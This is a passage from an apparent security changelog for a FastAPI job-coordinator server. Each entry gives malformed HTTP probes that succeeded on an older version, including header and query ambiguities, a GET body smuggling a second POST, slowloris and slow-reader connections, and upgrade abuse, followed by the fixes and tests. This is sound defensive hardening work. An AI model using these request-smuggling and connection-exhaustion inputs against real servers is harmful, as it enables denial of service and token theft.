    X-A: a<0x01>b  or  a<0x7f>b          200, job queued  400
    Content-Length: 042                  200, job queued  200, job queued

An HTTP/0.9 request has no headers at all, so a reader that believes the version sees the
token, the length and the body as something else entirely; `HTTP/2.0` isn't HTTP/1 framing.
HTTP/1.1 requires exactly one Host (RFC 9112 3.2), but the browser guard only checked a Host
that was there. Control characters are where readers disagree about where a value ends. A
leading zero is a second way to write the same number.

Fixed (`plain-head-v1`, new `app/plain_head.py`, standard library only). Right after
`length-only-v1`, before `plain-path-v1`, the browser guard, the rate limiter, any route or token
check, with `Connection: close`:

- any version but HTTP/1.0 and 1.1 gets `505 http version not supported: ...`;
- no `Host` or two of them, a header name that isn't an HTTP token, a header value with a
  control character other than tab, and a `Content-Length` that isn't plain digits (no sign,
  list, space inside, or leading zero) get `400 ambiguous request: ...`.

`/health` is not exempt; a refusal uses no rate-limit bucket and never counts as a failed login;
the line is still logged. The worker, the operator tools, browsers and curl all send HTTP/1.1
with one Host and a plain length, so nothing honest changes. Tabs and bytes above 127 (both
parsers agree on them) still pass.

Seen and left alone: `Content-Length: 42, 42` and `Content-Length:  42 ` are taken by h11 and
refused by httptools, but h11 tidies them to a plain `42` before the app sees them, so every
reader that takes them agrees on the length.

Not fixed, because the app can't see them (candidates for a later pass): h11 takes bare line
feeds (`\n` without `\r`) and folded header lines (a line starting with a space, joined to the
one before); httptools takes two spaces between the method and the path. Each parser hands the
app a tidy result, so nothing in the coordinator can tell these from honest requests. A fix would
have to read the raw bytes before the parser does. *(0.5.277: `python -m app.serve` now does, for h11's bare
line feeds and folded lines; see `plain-lines-v1` below.)*

Tests: 77 in `tests/test_plain_head.py` (HTTP/1.0 and 1.1 pass and nine other versions get 505;
no Host and two Hosts; eight control characters in a value and one in the Host; tab, UTF-8,
a byte above 127, an empty value pass; seven names that aren't tokens; six plain lengths pass
and twelve other spellings are refused; strange values never shown raw; short plain reasons;
through the app: nothing queued, the connection closed, refused before the rate limiter and the
token check, `/health` not exempt, HTTP/1.0 and 1.1 still working; a real uvicorn server with both
parsers: HTTP/0.9 and 2.0, no Host, `0x01` and `0x7f`, a leading zero, and honest HTTP/1.0 and 1.1
requests). **15 fail on 0.5.258**, among them every finding in the table above. Thirteen
deliberate breaks (guard off, connection kept open, `2.0` allowed, the version check dropped,
505 sent as 400, a missing Host allowed, DEL allowed, tab refused, a leading zero allowed, the
length check off, the name check off, a strange value shown raw, header names not lower-cased):
**13 of 13 caught**. Not checked: a real reverse proxy in front of uvicorn (none set up yet).

## A request body said to be JSON one plain way (0.5.260, `plain-type-v1`)

Code audit, hundred-and-fifty-third pass. The last seven passes asked "do two readers of the same
request see the same request?" of the body, the query string, headers named twice, where the body
ends, the path, what comes after the body and the rest of the head. This one asks it of
`Content-Type`, the header that tells a reader *how* to decode the body.

Shown on 0.5.259 (FastAPI 0.163.1; `POST /v1/jobs` with a valid submitter token and the same
plain UTF-8 JSON body each time; the test client and a real uvicorn server with both parsers):

    Content-Type                          result on 0.5.259
    application/json; charset=latin-1     200, job queued
    application/json; charset=utf-16      200, job queued
    application/vnd.evil+json             200, job queued
    application/json; foo=bar             200, job queued
    application/json;                     200, job queued
    Application/JSON                      200, job queued

The coordinator read the bytes as UTF-8 JSON whatever the header said. A filter or proxy in front
that follows the header reads something else: as Latin-1, the two bytes of an accented `é` are two
other letters; as UTF-16 the whole body is noise a JSON-checking filter can't parse and may pass
unchecked; a filter that only inspects `application/json` skips a `+json` type entirely; an
exact-match rule misses the other spellings. Already refused (422 from FastAPI): no type at all,
`text/plain`, form types, `text/json`, `application/jsonx`, two types in one value.

Fixed (`plain-type-v1`, new `app/plain_type.py`, standard library only). Right after
`plain-path-v1`, before the browser guard, the rate limiter, any route or token check, a request
that carries a body (a `Content-Length` other than 0; since `length-only-v1` there is no other way
to send one) whose `Content-Type` isn't exactly `application/json`, optionally followed by
`;charset=utf-8` (no space or one before `charset`; `utf-8` in any case), gets
`415 unsupported media type: ...` with `Connection: close`. The body is never read. Two
`Content-Type` headers are left to `one-value-v1`, which answers 400 "'content-type' appears twice"
before any route. A request with no body is never asked for a type. `/health` is not exempt; a
refusal uses no rate-limit bucket and never counts as a failed login; the line is still logged.

Honest use is unchanged: httpx's and requests' `json=` (the worker, the operator tools, `submit`,
`challenge_pool`, the rehearsal) and the test client send `application/json`, and the docs' curl
lines say `-H "Content-Type: application/json"` (a test now checks every documented curl line that
sends a body says so). A script that sent JSON as `text/plain` or with no type was already refused
with 422; it now gets 415 and a reason that says what to send.

Tests: 88 in `tests/test_plain_type.py` (six plain spellings pass and 33 others are refused; a body
with no type; no body never asked; header names in any case; two types left to `one-value-v1`; a
short plain reason; through the app: each finding queues nothing, the connection is closed, types
FastAPI already refused now get 415, honest JSON and `json=` still work, a bodyless POST needs no
type, the operator pause is guarded, refused before the rate limiter, the token check and the
browser guard, and logged; the docs' curl lines; a real uvicorn server with both parsers: the six
findings, nothing read after a refusal on a kept-open connection, honest JSON still taken).
**27 fail on 0.5.259**, among them every finding in the table above on both parsers. One older
test changed: `test_one_value.py`'s two-types test still gets its 400 because the new rule leaves
duplicates to `one-value-v1`. Twelve deliberate breaks (connection kept open, 400 instead of 415,
any charset allowed, the type in any case, `+json` types allowed, the body never seen, a missing
type allowed, duplicates answered here, the length header's name case, the `;` optional, anything
allowed after, the refusal not logged): **12 of 12 caught**. Not checked: a real reverse proxy or
filter in front of uvicorn (none set up yet).

## A query string written one plain way (0.5.261, `plain-query-v1`)

Code audit, hundred-and-fifty-fourth pass. The last eight passes asked "do two readers of the same
request see the same request?" of the body, headers named twice, where the body ends, the path,
what comes after the body, the rest of the head and `Content-Type`. This one asks it of the query
string, the part after `?` that carries `sign`, `until`, `limit`, `worker_id` and `pins`.

Shown on 0.5.260 (FastAPI 0.163.1, Pydantic 2.14.3; `GET /v1/rewards/report` with the operator
token; the test client and a real uvicorn server with both parsers):

    query                                 result on 0.5.260
    until=10&sign=1                       200, report SIGNED
    until=10&sign=on / yes / YES / y / t  200, report SIGNED
    until=10&sign=True / TRUE / On        200, report SIGNED
    until=10&si%67n=true                  200, report SIGNED (%67 is g)
    until=10&sign=%74rue                  200, report SIGNED (%74 is t)
    until=1_0&sign=true                   200, period ending at 10 SIGNED
    until=010 / +10 / %2B10 / 10.0        200, period ending at 10 SIGNED
    until=%2010 / 10%20 (a space)         200, period ending at 10 SIGNED

Pydantic reads all of those switches as true and all of those numbers as 10, and the framework
decodes `%` escapes in names and values. A rule in front written as "never pass `sign=true` from
outside", a log search for signed reports, or a reader that parses `1_0` as 1 or `010` as 8 sees a
different request from the one the coordinator signed. The same on `/v1/ledger?limit=5.0`,
`limit=%35`, `order=newes%74` and `/v1/operator/review?needs_person_only=on`, and on
`/v1/jobs/next?worker_id=wk%2Da` (served as rig `wk-a`).

Fixed (`plain-query-v1`, new `app/plain_query.py`, standard library only). Right after
`plain-path-v1`, before `plain-type-v1`, the browser guard, the rate limiter, any route or token
check, a query that isn't written the one plain way is refused: `400 ambiguous request: ...` for a
shape or character that could be read two ways, `422 invalid query: ...` for a number or switch
not written plainly (the code FastAPI already gave `limit=lots`). The reason never repeats a value
from the query, as `ledger-pages-v1` never did:

* pieces split by `&` only, none empty, each exactly one `name=value`;
* names of lowercase letters and `_` only (no `%`, no `+`);
* values of letters, digits and `-._~:,` only; `,` and `:` may also come as `%2C` and `%3A` (any
  case), because httpx writes them that way in `pins` and `after`. No other `%` escape, no `+`
  (a space to the framework, a plus to other readers), no `;`, nothing outside ASCII;
* `since`, `until` and `limit` in plain decimal (`0`, or digits with no leading zero);
* `sign` and `needs_person_only` exactly `true` or `false`.

A name the coordinator doesn't read is held to the character rules and otherwise ignored, as
before. A name written twice is left to `one-value-v1`, which says so more clearly. `/health` is
not exempt; a refusal uses no rate-limit bucket and never counts as a failed login; the line is
logged without the query. A test reads every route and fails if a number or switch is added to the
query without being listed in the rule.

Honest use is unchanged: the worker's `worker_id` and `pins`, the rehearsal's and operator tools'
`params=` (httpx writes `true` for True and escapes `,` and `:`), and every query in the docs
(`?sign=true`, `?limit=1&order=newest`, `?needs_person_only=true`) are already plain.

Tests: 249 in `tests/test_plain_query.py` (19 plain queries pass and 73 other spellings are
refused, each with a short printable reason that says what to send and never repeats a value;
numbers and switches get 422, the rest 400; the route list matches the
rule's lists; through the app: each finding signs nothing and records no signed period, the ledger
and review findings are refused, `true` and `false` still work, httpx `params=` and the worker's way
of asking still lease, a rig named another way leases nothing, a name written twice still gets
`one-value-v1`'s reason, refused before the rate limiter, the token check and the browser guard,
`/health` guarded, logged without the query; a real uvicorn server with both parsers: all 19
findings refused, the plain way still signs). **71 fail on 0.5.260**, among them every finding in
the table above on both parsers. Two older tests changed wording only: `test_ledger_pages.py`'s
bad-page test and `test_rig_fit.py`'s bad-pins test now also accept the earlier 400 for a space,
`;`, line feed or non-ASCII letter (still refused, still never echoed). Twelve deliberate breaks
(any `%` escape allowed, `sign=1` allowed, a leading zero allowed, escapes in names, empty pieces,
`+`, `;`, two `=` in a piece, switches in any case, the whole query lowercased, 400 for
everything, a value repeated in the reason): **12 of 12 caught**. Not checked: a real reverse
proxy or filter in front of uvicorn (none set up yet).

## Request body fields read as written (0.5.262, `plain-fields-v1`)

Code audit, hundred-and-fifty-fifth pass. The last nine passes asked "do two readers of the same
request see the same request?" of the body's bytes, the query string, headers named twice, where
the body ends, the path, trailers, the rest of the head, `Content-Type` and the query's spelling.
This one asks it of the body's *fields*: the keys and values inside the JSON.

Shown on 0.5.261 (FastAPI 0.163.1, Pydantic 2.14.3; the test client and a real uvicorn server
with both parsers), each answered 200:

    body                                               what the coordinator did
    POST /v1/challenges  "target_wroker": "wk-a"       key dropped: hidden test for ANY rig
    POST /v1/challenges  "blend_chek": true            key dropped: no blend check
    POST /v1/challenges  "answer_model_sha25": "..."   key dropped: no model-file check
    POST /v1/jobs        "reward_point": 500           key dropped: default points paid
    POST /v1/jobs        "expected_result": "..."      key dropped: a test sent as normal work
    POST /v1/jobs        "reward_points": "10" / "1_0" / " 10 " / 10.0     read as 10
    POST /v1/jobs        "reward_points": true         read as 1 point
    POST /v1/challenges  "blend_check": "yes" / "on" / 1   read as true; "off" as false
    POST /v1/enrollments "practise": true              key dropped
    POST /v1/workers/register "capabilites": [...]     key dropped: rig registered demo-only
    POST /v1/jobs/{id}/submit "started_at": "1", "completed_at": 2.0   read as numbers
    POST /v1/operator/pause "resume_at": ...           key dropped

Pydantic's defaults ignore a key the model doesn't have and turn other JSON types into the one
the field wants. So a reader in front that checks `typeof reward_points === "number"`, or treats
"no `target_worker`" as first-come, saw a different request from the one the coordinator acted
on, and an operator's typo silently did something else than what was typed.

Fixed (`plain-fields-v1`). Every request body model now derives from `PlainBody` in
`app/models.py` (`extra="forbid"`, `strict=True`): a key the route doesn't have, or a value of
another JSON type (a string or `true` for a number, a number or string for `true`/`false`, a
decimal for a whole number), is **422** and nothing is queued, registered, paused or accepted
(a refused registration doesn't use up the code; a refused result leaves the job with the rig).
The 422 keeps `input-limits-v1`'s rule of never repeating what was sent: an unknown key is named
only when it is plain (lowercase ASCII letters, digits and `_`, at most 64), with
`"hint": "did you mean target_worker?"` when it is close to a real field; any other key shows as
`(not a plain field name)`. Each such problem carries `"rule": "plain-fields-v1"`; older 422s
(ranges, patterns) are unchanged.

Honest use is unchanged: the worker's registration and results, `challenge_pool issue`, `submit
send` (which already refused unknown keys; a test keeps its field list equal to the coordinator's),
the rehearsal and every curl body in the docs send only known keys with plain JSON types. A test
reads every route and fails if a body model isn't a `PlainBody`, and another validates each
documented curl body against its route.

Tests: 87 in `tests/test_plain_fields.py`. **63 fail on 0.5.261**, among them the findings above
through the app and on a real uvicorn server with both parsers. Thirteen deliberate breaks
(unknown keys ignored, strict off, one model each left forgiving, uppercase keys called plain, the
plain-key pattern without its end anchor, a non-plain key repeated, no hint, a hint for anything,
no rule tag, the rule tag on every 422): **13 of 13 caught**. Not checked: a real reverse proxy or
filter in front of uvicorn (none set up yet).

## Every reply says "don't keep a copy" (0.5.263, `no-store-v1`)

Code audit, hundred-and-fifty-sixth pass. The last ten passes asked whether a reader in front of
the coordinator sees the same *request*; this one asks what such a reader does with the *reply*.
A caching proxy (nginx, Varnish, a CDN) keeps a reply when nothing says not to, and hands it to
the next request for the same address.

Shown on 0.5.262 with a real nginx 1.24 caching proxy in front of the real uvicorn coordinator
(both of uvicorn's parsers), set up with the common `proxy_cache_valid 200 1m;` line:

    request through nginx                          answer
    GET /v1/operator/health  with the token        200, X-Cache: MISS
    GET /v1/operator/health  NO token              200, X-Cache: HIT, the operator's bytes
      (the same stranger straight to uvicorn:      403)
    GET /v1/ledger           with the token        200, the live operator view
    GET /v1/ledger           NO token              200, X-Cache: HIT, the operator's bytes
      (the same stranger straight to uvicorn:      the delayed public view)

The operator token travels in `X-Operator-Token`, a header no cache knows is a password, and no
coordinator reply said anything about caching. The live ledger is exactly what `public-delay-v1`
holds back (a rig could spot a hidden test or a re-check from it), and the review queue, vouch
check, a rig's own replies and the one-time replies (`worker_key`, enrollment codes) were in the
same position.

Fixed (`no-store-v1`, `app/reply_headers.py`). Every reply, whatever made it (a route, a refusal
by one of the guards, a 404 for an unknown path, 405, 413, 415, 422, 429, the 503 while paused,
even the framework's own 500), now carries

    Cache-Control: no-store
    X-Content-Type-Options: nosniff

exactly once: the wrapper sits outside the whole middleware stack, and a header of the same name
set anywhere inside is replaced, never doubled. Nothing else about a reply changes; the worker,
the operator tools and the site never used a cached reply. Same nginx after: the stranger gets
403 and the public view, and nothing is stored.

Tests: 39 in `tests/test_no_store.py`; **33 fail on 0.5.262** (every route with and without the
token, the one-time replies, each kind of refusal, the 500, real uvicorn with both parsers, and
the nginx case itself, which runs where nginx is installed and is skipped otherwise). Twelve
deliberate breaks (header names matched case-sensitively, inside headers never removed or always
kept, `nosniff` dropped, `no-cache` instead of `no-store`, the wrapper on the wrong scope type,
only on 200s, not wrapped, unwrapped again, added as an inner middleware so the 500 misses it,
not called at all, one header cut off): **12 of 12 caught**.

Honest limit: a cache told to ignore what the server says (nginx `proxy_ignore_headers
Cache-Control`, a CDN rule that caches everything for a fixed time) still can. Don't set one up
in front of the coordinator.

## A body only where it means something; no redirects (0.5.264, `no-get-body-v1`)

Code audit, hundred-and-fifty-seventh pass. It asks what happens to the part of a request the
coordinator answers *without reading*: the body of a request refused early (bad path or query,
the browser guard, the rate limiter, an unknown route) or sent to a route that takes none (every
GET). Shown on 0.5.263 with a real uvicorn server, both parsers, raw bytes on one connection,
each body being a whole second `POST /v1/jobs` with a valid submitter token:

    request (body = a hidden second request)       answer on 0.5.263
    POST /nope, POST /health, POST /v1/jobs?a=%20,  one reply (404, 405, 400, 403, 422);
      POST /v1/jobs with a foreign Origin             body thrown away, no job queued
    GET /health, GET /v1/ledger with a body         200, body ignored
    POST /v1/jobs/  (one trailing slash)            307 to http://<Host>/v1/jobs

The first line is good news: the coordinator agrees with itself on where a request ends, and a
body it never read is never run as a request. That is now a standing test. The other two lines
were fixed:

- **A GET with a body.** RFC 9110 9.3.1 says content in a GET "has no generally defined
  semantics" and warns that it can be used for request smuggling. A reader in front that takes a
  GET to end at its head passes the body on as the next request, while the coordinator, which
  honours `Content-Length`, would read the start of the *next* request (maybe someone else's,
  with their token) as this one's body. Now any method but POST, PUT and PATCH that declares a
  body (a `Content-Length` other than 0, or any `Transfer-Encoding`) gets **400 ambiguous
  request** with `Connection: close`, right after `plain-head-v1` and before the path check,
  browser guard, rate limiter, routes and token checks. `Content-Length: 0` is still fine.
- **The trailing-slash redirect.** The framework answered `/v1/jobs/` with a 307 whose address
  it built from the request's `Host` (and, from 127.0.0.1, `X-Forwarded-Proto`). `curl -L`
  followed it and **sent `X-Submitter-Token` again** (curl resends custom headers on every
  redirect). Behind an https proxy that sets no `X-Forwarded-Proto`, the address was plain
  `http://`. The app is now built with `redirect_slashes=False`: a trailing slash is a plain 404,
  and no coordinator reply ever sends a client somewhere else. `plain-path-v1` still lets one
  trailing `/` through to the router, which now answers 404.

Honest use is unchanged: the worker, the operator tools and every command in the docs send GETs
without a body and never use a trailing slash or `-L`.

Tests: 48 in `tests/test_no_get_body.py`; **17 fail on 0.5.263** (the GET-with-body cases
through the app and on the real server with both parsers, the connection closing before a second
request is read, the ordering before the rate limiter and token check, every route with a
trailing slash, and `curl -L` sending the token once). The other 31 are the rule on its own,
honest use, and the standing tests above. Eight deliberate breaks (the rule switched off, GET
allowed a body, `Content-Length: 0` refused, `Transfer-Encoding` not looked at, the method echoed
raw, header names matched case-sensitively, redirects back on, no `Connection: close`): **8 of 8
caught**.

Honest limits: no real proxy that ignores a GET's `Content-Length` was tried (nginx, the one
installed here, passes the body on correctly), so the risk is the RFC's and the shape is closed
before anyone finds out the hard way. POST routes that read no body (`/v1/jobs/next`,
`/v1/workers/{id}/revoke`) still take one and throw it away; every reader agrees on where a
POST's body ends, so nothing there to fix.

## Slow clients cut off (0.5.265, `slow-client-v1`)

Code audit, hundred-and-fifty-eighth pass. The last passes asked what the coordinator does with
a request; this one asks what happens **before there is one**: a connection that opens and then
sends nothing, or sends a request one byte at a time ("slowloris"). Shown on 0.5.264 with the
Quick start's own command until then,

    uvicorn app.main:app --host 127.0.0.1 --port 8000 --no-access-log --no-proxy-headers --http h11

with raw sockets from one address and no token:

    connection                                       after 30 s on 0.5.264
    connected, sent nothing                          still open
    half a request head, then one byte every 5 s     still open
    a head with Content-Length: 1000, then one       still open, the coordinator waiting
      body byte every 5 s                              for the body
    ~300 idle connections (open-file limit 256)      next honest GET /health: connection reset
    Ctrl-C with the dribbled body still open         the server never stopped

Why: uvicorn arms its keep-alive timer (5 s) only after it has sent a reply, never when a
connection opens, and any byte that arrives cancels it. No request ever finished, so nothing
reached the app and the rate limiter never saw any of it. Every open connection uses one of
the process's open files, which the ledger, its lock and the signing key share (systemd gives a
service 1024 unless told otherwise). One machine, no token, a few hundred connections: nobody
else gets in.

Fixed: **`python -m app.serve --host 127.0.0.1 --port 8000`** is now the Quick start's command.
It runs uvicorn with the same options as before (h11 reader, no access log, uvicorn's proxy
headers off) and its h11 connection with three limits added (`GuardedH11Protocol`,
`app/slow_client.py`). uvicorn's own command can't take a connection class, which is why it
needed a launcher:

- **One whole request in time.** From the moment a connection opens, or the moment the last
  reply finished, the client has `REQUEST_DEADLINE_SECONDS` (default 30, 2 to 3600) to send a
  complete request, head and body. Too slow gets `408 Request Timeout` (when no reply is on its
  way) and the connection is closed. Bytes arriving don't restart the clock; the time the
  coordinator spends answering doesn't count.
- **Connections per address.** At most `MAX_CONNECTIONS_PER_ADDRESS` (default 32) open at once
  from one address, IPv6 per `IPV6_CLIENT_PREFIX` block as for the rate limiter. An address in
  `TRUSTED_PROXIES` is left out of this count, because all of a proxy's clients arrive from it:
  the proxy must keep its own per-client limits.
- **Connections in all.** At most `MAX_CONNECTIONS` (default 512), lowered by itself so that 64
  of the process's open files are always left for the coordinator's own (it first raises its
  soft limit up to the hard one, and says so if it still had to lower the cap). One over gets
  `503` with `Retry-After: 5` and is closed at once.

Ctrl-C now waits at most `REQUEST_DEADLINE_SECONDS` for requests still running. Refusals happen
before any byte of a request is read, and their log lines (`bnh.slow_client`, rule
`slow-client-v1`) carry only the kind and a count, never an address, path or header. Operator
health's `slow_clients` shows the limits and how many connections each one cut. The old
`uvicorn` command still works, but the coordinator then logs a warning at start-up and operator
health lists it among its warnings.

Same probe after the fix: the three slow connections got `408` and were closed; the honest
request from a second address (`127.0.0.2`) got `200` while the first address held its 32
connections (a 33rd from it got `503`); Ctrl-C stopped the server; no "too many open files".

Honest use is unchanged: the worker and every tool send a whole request at once, and a rig
polling on one kept-alive connection gets a fresh 30 s after each reply.

Tests: 23 in `tests/test_slow_client.py`, with real uvicorn servers, the real `python -m
app.serve` and `python -m uvicorn` commands end to end, and the Quick start (which CI runs word
for word) on the new command. One test keeps the finding on record (plain uvicorn's h11 leaves a
silent connection open). 13 deliberate breaks (every byte restarting the clock, no clock at
connect, no clock after a reply, no per-address cap, no total cap, proxies counted, no 408, no
408 on a kept-alive connection, the launcher without the guard, no start-up note, Ctrl-C without
a limit, an address in the log, the cap not fitted to the open-file limit): **13 of 13 caught**.

Honest limits: a client that sends its request fast and then reads a big reply very slowly was
not cut yet (fixed in 0.5.266, `slow-reader-v1`, below); the per-address cap means people
behind one shared address (a school, a carrier's NAT) share 32 connections, which is plenty for
rigs that open one each; a flood from many addresses still needs a firewall or proxy in front
(threat model #17). Only the h11 reader is guarded, which is the only one the docs start.

## Slow readers cut off (0.5.266, `slow-reader-v1`)

Code audit, hundred-and-fifty-ninth pass: the gap `slow-client-v1` left, a client that sends its
request quickly and then **reads the reply slowly, or not at all**.

Shown on 0.5.265 with `GuardedH11Protocol` (request deadline 2 s) and raw sockets, no token:

- A client that pipelined 20,000 `GET /health` requests in one write and never read a byte was
  **still connected 20 s later**, with 64 KiB of replies in the server's buffer and one
  coordinator task stuck waiting to write the next reply. uvicorn waits for "the client has
  room again" with no time limit, and the request deadline never saw it (the client had
  finished sending). Stopping the server then waited out the whole grace period and cancelled
  the task.
- One reply bigger than the socket buffers (an 8 MiB stand-in), never read, held its
  connection the same way: uvicorn's keep-alive close, and our own 408 close, wait for the
  buffer to empty before the socket really closes.

Each such connection keeps an open file, a connection slot (one of an address's 32) and the
unsent bytes in memory, for as long as the client likes.

Fixed (`app/slow_client.py`, in force under `python -m app.serve`):

- **Replies taken in time.** Once more than 64 KiB of replies wait unsent on a connection
  (uvicorn pauses writing there), or a reply finishes with bytes still unsent, a clock of
  `REPLY_DEADLINE_SECONDS` (default 30, 2 to 3600) starts. When it runs out, the client must
  have taken at least 64 KiB of what was waiting (all of it, if less was waiting), and a new
  clock starts from what is left; too little and the connection is **dropped** (abort, not
  close, since close waits for the buffer). Dropping it also frees the coordinator task that
  was waiting to write. At the default that asks for about 2 KB/s.
- **"Taken" means acknowledged by the client's machine.** The kernel's own send buffer sits in
  front of ours and can hold megabytes, so counting only our buffer missed an honest reader's
  first megabytes. The first version of this fix cut a 4 MB/s reader of one 8 MiB reply after
  1.6 MB, with our buffer not yet moved. On Linux the coordinator now reads the connection's
  acknowledged byte count (`tcp_info.bytes_acked`); elsewhere it falls back to our buffer.
- **No 408 behind a reply still being read.** The request clock (`slow-client-v1`) starts when
  a reply is handed over, so a client still reading a big reply when it ran out got a 408
  tacked on after the reply and the connection closed. Now, while a reply is still waiting
  (ours or the kernel's) and the client keeps taking steps as above, the clock starts again.

Operator health's `slow_clients` now shows `reply_deadline_seconds` and the count
`cut.reply_not_taken`, and log lines for this cut carry `"rule": "slow-reader-v1"` (no address,
path or header). Ctrl-C waits at most the longer of the two deadlines.

Same probes after: the pipelined flood and the unread 8 MiB reply were dropped about 2 s after
their backlog built up (in the real `python -m app.serve`, once the flood had backed up), the
stuck task was freed, and stopping took 0.1 s instead of the grace period; an honest reader
taking 8 MiB at about 2.5 MB/s over more than the deadline got every byte and reused the
connection, with no cut of either kind.

Tests: 21 in `tests/test_slow_reader.py` (real uvicorn servers with the real coordinator
and a stand-in app for big and streamed replies, the progress rule on its own, the settings and
launcher, and the real `python -m app.serve` end to end, checked through operator health).
**18 of the 21 fail on 0.5.265**; the 3 that pass on both are the honest-use tests. 12 deliberate
breaks (close instead of abort, no clock on pause, no clock after a reply, a fresh clock on every
write, counting only our buffer, the wrong `tcp_info` field, the 408 behind a reply, a step too
big, no counter, the shutdown wait, the setting not read, not stopping the clock when the backlog
clears): **11 caught**; the 12th changes nothing observable, because a running clock re-checks
progress when it fires.

Honest limits: a client can still hold a connection by taking about 2 KB/s, so one address
holds its 32 slots at that cost (the cap, not this rule, bounds it); the reply in memory is at
most one reply plus 64 KiB per connection, and the largest coordinator reply is one ledger page
(1,000 entries); off Linux, progress is counted from our buffer only, which is stricter for big
replies. Only the h11 reader is guarded, as before.

## No protocol switching (0.5.267, `no-upgrade-v1`)

Code audit, hundred-and-sixtieth pass. The last two passes put limits on every connection
`python -m app.serve` accepts. This one asks whether a client can take its connection **out**
of the guarded class. HTTP/1.1 lets a request ask to switch protocols (`Connection: Upgrade`
plus `Upgrade: websocket` or `h2c`, RFC 9110 7.8). The coordinator has no WebSocket route and
speaks only HTTP/1, but `uvicorn[standard]` installs the `websockets` library, and uvicorn uses
it unless told not to.

Shown on 0.5.266 with the real `python -m app.serve` (request deadline 3 s, 4 connections per
address) and raw sockets from one address, no token:

    request                                         answer on 0.5.266
    GET /health + WebSocket upgrade headers         403 from uvicorn's WebSocket class; none of
                                                    the coordinator's checks ran, no no-store
    200 of those with an 8 KB query                 1.6 MB of log, each line with the client's
                                                    address:port and the whole query
    20 upgrades with an unsent body, cap 4          all 20 held; a 21st plain request got 200
    GET /health + Upgrade: h2c                      uvicorn logged "Unsupported upgrade
                                                    request." for each, then passed it on

The upgraded connections had left the per-address count, and only the request deadline's
leftover timer closed them (writing a 408 into what was by then a WebSocket connection). The
log lines came from uvicorn's WebSocket class, at info level, with the access log off; the
coordinator's own lines never carry an address or a query, and the rate limiter never saw them.

Fixed (new `app/no_upgrade.py`, standard library only):

- `python -m app.serve` starts uvicorn with `ws="none"`, and `GuardedH11Protocol` never hands a
  connection to another protocol class and logs nothing about the request, so every request on
  every connection stays under the connection limits and reaches the coordinator's checks.
- Any request with an `Upgrade` header, or `upgrade` named in any `Connection` header, gets
  **400 ambiguous request** with `Connection: close`, right after `plain-head-v1` and before the
  body, path and query checks, browser guard, rate limiter, routes and token checks. A reader in
  front that thinks the connection switched would otherwise pass on what follows unread, while
  the coordinator reads it as HTTP.

Same probes after: every upgrade request got the coordinator's 400 and was closed at once (0 of
20 held); 200 WebSocket attempts with an 8 KB query wrote 72 KB of log (path only, no address,
no query) instead of 1.6 MB; no "Unsupported upgrade" lines.

Honest use is unchanged: the worker, the operator tools, the test client and every command in
the docs send plain HTTP/1.1 and never ask to switch.

Tests: 33 in `tests/test_no_upgrade.py`; **24 fail on 0.5.266** (given only the rule's name, with
no behaviour behind it). The 9 that pass on both are honest headers, honest requests, a missing
header list, and the record of what uvicorn's own h11 connection does. Ten deliberate breaks
(`ws="none"` dropped, the guarded class upgrading again, it logging the warning again, the check
switched off, the `Upgrade` header not looked at, `Connection` not looked at, tokens compared
case-sensitively, spaces not trimmed, the whole `Connection` value compared as one token, no
`Connection: close`): **10 of 10 caught**.

Honest limits: started with uvicorn's own command instead (no `ws="none"`), WebSocket requests
still go to uvicorn's WebSocket class, are rejected there with 403 and are logged with the
client's address, like the other limits that command lacks (it warns at start-up). Only the h11
reader is guarded, as before.

## No pages the coordinator didn't write (0.5.268, `no-framework-pages-v1`)

Code audit, hundred-and-sixty-first pass. The last passes looked at what a client sends; this
one asks what the coordinator serves that **we never wrote**. FastAPI adds four routes of its
own unless told not to, and the coordinator never told it: `GET /docs` (Swagger UI, an
interactive page with a form field for `X-Operator-Token` on every operator route and for a
rig's `Authorization` key on the worker routes), `GET /docs/oauth2-redirect`, `GET /redoc` and
`GET /openapi.json` (a map of every route and parameter). This README even sent you to the
`/docs` page on your own coordinator.

The two pages load their code from outside: `swagger-ui-dist@5` and `redoc@2` from
cdn.jsdelivr.net (a floating major version, no integrity check), plus Google fonts and an icon
from fastapi.tiangolo.com, each told the coordinator's address in the `Referer`. That code runs
**as the coordinator's own page**, so `browser-guard-v1` sees its requests as the coordinator's
(`Sec-Fetch-Site: same-origin`) and lets them through, and it can read every reply.

Shown on 0.5.267 with a real Chromium against the real `python -m app.serve`, the CDN file
swapped for a stand-in (what a hijacked package release or CDN would serve):

    what the stand-in did, from /docs                  result on 0.5.267
    read GET /v1/ledger                                the reply, in full
    read GET /openapi.json                             all 18 routes and their headers
    the page sends the operator token ("Try it out")   200, and the stand-in had a copy

Fixed (new `app/no_framework_pages.py`, standard library only):

- The app is built with all four pages switched off, so those paths are a plain **404** like
  any unknown path. Nothing in the project used them.
- `ROUTES` lists every route the coordinator serves (18). `create_app` stops with an error if
  the app has any other route, so a FastAPI upgrade that adds a page, or a new route nobody
  listed, fails the tests instead of going live.
- Every reply also carries `Content-Security-Policy: default-src 'none'; frame-ancestors
  'none'; base-uri 'none'; form-action 'none'` and `Referrer-Policy: no-referrer`, next to
  `no-store-v1`'s two headers: if a browser ever shows a coordinator reply as a page, it may
  load, run, frame or send nothing from it.
- `python -m app.no_framework_pages` prints the route list and who may call each route, with
  no server, no browser and none of the project's packages. It replaces the docs page.

Same probe after: `/docs`, `/redoc` and `/openapi.json` got 404, the browser asked no outside
host for anything, and a script added to a coordinator reply shown as a page was blocked.

Tests: 36 in `tests/test_no_framework_pages.py` (one with a real Chromium, skipped where
Playwright isn't installed, as in CI); **20 fail on 0.5.267** with the new file present but not
wired in. The 16 that pass on both test the new file on its own, honest use and the route
table. 10 deliberate breaks of the fix: **10 of 10 caught**.

Honest limits: this covers pages the coordinator serves. A web page elsewhere can still send
requests to it (that is `browser-guard-v1`), and a program already on the machine can send
anything. The JSON replies were never run as code by a browser (`nosniff` and a JSON type), so
the two new headers are a second lock, not the fix.

## A refusal sent before the body was asked for closes the connection (0.5.269, `expect-close-v1`)

Code audit, hundred-and-sixty-second pass. The last passes asked where one request ends and the
next begins when a reader in front and the coordinator might disagree. This one asks about the
one header that lets the **client** decide whether a body follows at all: `Expect:
100-continue` (RFC 9110 10.1.1). A client that sends it sends the head, waits for the server's
`100 Continue`, and only then sends the body. If the server answers with a final status
instead, the client may leave the body out and send its next request on the same connection.
The RFC asks a server that answers early to say whether it will close or keep reading the body;
the coordinator said neither. curl adds this header by itself for long bodies (over 1 KB in
curl 7.x, as on Ubuntu 22.04; over 1 MB in curl 8), so an honest job submission can carry it.

Shown on 0.5.268 with raw sockets against the real coordinator (`GuardedH11Protocol`, as
